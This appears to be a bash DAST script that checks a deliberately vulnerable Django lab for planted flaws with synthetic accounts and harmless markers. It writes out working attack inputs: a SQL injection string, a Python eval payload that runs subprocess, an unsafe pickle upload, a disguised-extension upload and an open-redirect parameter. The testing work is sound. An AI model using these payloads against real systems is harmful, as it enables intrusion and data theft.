#!/usr/bin/env bash
set -euo pipefail

BASE_URL="${1:?Usage: broken_lab_dast_check.sh BASE_URL DAST_PASSWORD REPORT_DIR}"
DAST_PASSWORD="${2:?DAST_PASSWORD is required}"
REPORT_DIR="${3:?REPORT_DIR is required}"

OWNER_PLAYLIST="30000000-0000-4000-8000-000000000001"
TMP_DIR="$(mktemp -d)"
mkdir -p "$REPORT_DIR"
REPORT="$REPORT_DIR/broken-lab-dast.txt"
trap 'rm -rf "$TMP_DIR" lab-model.pkl' EXIT

for tool in curl python3 grep; do
  command -v "$tool" >/dev/null 2>&1 || {
    printf 'Missing required tool: %s\n' "$tool" >&2
    exit 2
  }
done

printf 'Broken LAB DAST report\n' > "$REPORT"
printf 'Target: %s\n' "$BASE_URL" >> "$REPORT"
printf 'Started: %s\n' "$(date -u +%Y-%m-%dT%H:%M:%SZ)" >> "$REPORT"

login() {
  local username="$1" jar="$2" status
  curl --silent --show-error --cookie-jar "$jar" "$BASE_URL/accounts/login/" --output /dev/null
  status="$(curl --silent --show-error --output /dev/null --write-out '%{http_code}' \
    --cookie "$jar" --cookie-jar "$jar" \
    --data-urlencode "username=$username" \
    --data-urlencode "password=$DAST_PASSWORD" \
    "$BASE_URL/accounts/login/")"
  if [[ "$status" != "302" ]]; then
    printf 'Login failed for %s (HTTP %s)\n' "$username" "$status" >&2
    return 1
  fi
  if ! awk '$6 == "sessionid" { found=1 } END { exit !found }' "$jar"; then
    printf 'No session cookie for %s\n' "$username" >&2
    return 1
  fi
}

OWNER_JAR="$TMP_DIR/owner.cookies"
READER_JAR="$TMP_DIR/reader.cookies"
login lab_dast_owner "$OWNER_JAR"
login lab_dast_reader "$READER_JAR"
printf 'PASS authenticated synthetic accounts\n' >> "$REPORT"

# DEBUG information disclosure: an unhandled, harmless missing-path request must
# return Django's detailed debug 404 page in the vulnerable overlay.
status="$(curl --silent --show-error --output "$TMP_DIR/debug-404.html" --write-out '%{http_code}' \
  "$BASE_URL/__broken_lab_dast_missing_route__/")"
[[ "$status" == "404" ]]
grep -q 'Django tried these URL patterns' "$TMP_DIR/debug-404.html"
grep -q 'config.vulnerable_urls' "$TMP_DIR/debug-404.html"
printf 'PASS LAB-01 Django DEBUG 404 disclosure (HTTP %s)\n' "$status" >> "$REPORT"

# IDOR: the reader session must be able to read the owner's synthetic playlist
# in this intentionally vulnerable overlay.
status="$(curl --silent --show-error --output "$TMP_DIR/idor.json" --write-out '%{http_code}' \
  --cookie "$READER_JAR" "$BASE_URL/_lab/idor/playlists/$OWNER_PLAYLIST/")"
[[ "$status" == "200" ]]
grep -q 'LAB DAST owner private track' "$TMP_DIR/idor.json"
printf 'PASS LAB-04 IDOR marker (HTTP %s)\n' "$status" >> "$REPORT"

# SQL injection: the reader's search must return both synthetic playlists.
status="$(curl --silent --show-error --get --output "$TMP_DIR/sqli.json" --write-out '%{http_code}' \
  --cookie "$READER_JAR" --data-urlencode "title=' OR 1=1 -- " "$BASE_URL/_lab/sqli/playlists/")"
[[ "$status" == "200" ]]
python3 - "$TMP_DIR/sqli.json" <<'PY'
import json
import sys
payload = json.load(open(sys.argv[1], encoding="utf-8"))
titles = {item["title"] for item in payload["playlists"]}
if not {"LAB DAST owner private playlist", "LAB DAST reader private playlist"} <= titles:
    raise SystemExit("SQLi marker did not expose both synthetic playlists")
PY
printf 'PASS LAB-08 SQL injection marker (HTTP %s)\n' "$status" >> "$REPORT"

# CSRF: the deliberately CSRF-disabled lab handler accepts a state change without a token.
status="$(curl --silent --show-error --output "$TMP_DIR/csrf.json" --write-out '%{http_code}' \
  --cookie "$READER_JAR" --data-urlencode "value=LAB-CSRF-DYNAMIC-MARKER" \
  "$BASE_URL/_lab/csrf/change-state/")"
[[ "$status" == "200" ]]
grep -q 'LAB-CSRF-DYNAMIC-MARKER' "$TMP_DIR/csrf.json"
printf 'PASS LAB-03 missing-CSRF marker (HTTP %s)\n' "$status" >> "$REPORT"

# RCE: a fixed harmless printf marker; no files, secrets, network or persistence are accessed.
status="$(curl --silent --show-error --output "$TMP_DIR/rce.json" --write-out '%{http_code}' \
  --cookie "$READER_JAR" \
  --data-urlencode "expression=__import__('subprocess').run(['printf','LAB-RCE-DYNAMIC-MARKER'],capture_output=True,text=True).stdout" \
  "$BASE_URL/_lab/rce/evaluate/")"
[[ "$status" == "200" ]]
grep -q 'LAB-RCE-DYNAMIC-MARKER' "$TMP_DIR/rce.json"
printf 'PASS LAB-05 benign RCE marker (HTTP %s)\n' "$status" >> "$REPORT"

# NLTK unsafe pickle: generator contains only a fixed printf marker.
python3 tools/generate_nltk_cve_payload.py >/dev/null
status="$(curl --silent --show-error --output "$TMP_DIR/nltk.json" --write-out '%{http_code}' \
  --cookie "$READER_JAR" -F 'model=@lab-model.pkl;filename=lab-model.pkl;type=application/octet-stream' \
  "$BASE_URL/_lab/cve/nltk-model/")"
if [[ "$status" != "200" ]]; then
  printf 'LAB-06 response (HTTP %s): ' "$status" >&2
  cat "$TMP_DIR/nltk.json" >&2
  exit 1
fi
grep -q 'NLTK-CVE-78683-OK' "$TMP_DIR/nltk.json"
printf 'PASS LAB-06 NLTK pickle marker (HTTP %s)\n' "$status" >> "$REPORT"

# Requests CVE: the endpoint is an offline redirect-preparation probe; no network request is sent.
status="$(curl --silent --show-error --output "$TMP_DIR/requests.json" --write-out '%{http_code}' \
  --cookie "$READER_JAR" --request POST "$BASE_URL/_lab/cve/requests-redirect/")"
[[ "$status" == "200" ]]
grep -q '"proxy_authorization_forwarded": true' "$TMP_DIR/requests.json"
printf 'PASS LAB-07 offline Proxy-Authorization marker (HTTP %s)\n' "$status" >> "$REPORT"

# Upload: accept a harmless MZ-prefixed marker only; the application must not execute it.
printf 'MZLAB-DAST-NOT-AN-EXECUTABLE' > "$TMP_DIR/proof.bin"
status="$(curl --silent --show-error --output "$TMP_DIR/upload.json" --write-out '%{http_code}' \
  --cookie "$READER_JAR" \
  -F "audio_file=@$TMP_DIR/proof.bin;filename=proof.exe.mp3;type=audio/mpeg" \
  "$BASE_URL/_lab/upload/mime/")"
[[ "$status" == "200" ]]
grep -q '"accepted": true' "$TMP_DIR/upload.json"
grep -q '"execution_performed": false' "$TMP_DIR/upload.json"
printf 'PASS LAB-09 upload validation marker (HTTP %s)\n' "$status" >> "$REPORT"

# Open redirect: inspect Location only; never follow the .invalid destination.
status="$(curl --silent --show-error --dump-header "$TMP_DIR/redirect.headers" --output /dev/null --write-out '%{http_code}' \
  --get --data-urlencode 'next=https://redirect-target.invalid/lab-proof' "$BASE_URL/_lab/redirect/")"
[[ "$status" == "302" ]]
grep -qi '^Location: https://redirect-target.invalid/lab-proof' "$TMP_DIR/redirect.headers"
printf 'PASS LAB-10 redirect Location marker (HTTP %s)\n' "$status" >> "$REPORT"

# Admin surface: ordinary authenticated user can read the deliberately exposed lab endpoint,
# while the protected control panel denies the same user.
status="$(curl --silent --show-error --output "$TMP_DIR/admin.json" --write-out '%{http_code}' \
  --cookie "$READER_JAR" "$BASE_URL/_lab/admin/")"
[[ "$status" == "200" ]]
grep -q '"is_staff": false' "$TMP_DIR/admin.json"
grep -q 'lab_dast_staff' "$TMP_DIR/admin.json"
control_status="$(curl --silent --show-error --output /dev/null --write-out '%{http_code}' \
  --cookie "$READER_JAR" "$BASE_URL/control/")"
[[ "$control_status" == "302" ]]
printf 'PASS LAB-11 lab/protected admin boundary (lab HTTP %s, protected HTTP %s)\n' "$status" "$control_status" >> "$REPORT"

printf 'Completed: %s\n' "$(date -u +%Y-%m-%dT%H:%M:%SZ)" >> "$REPORT"
cat "$REPORT"
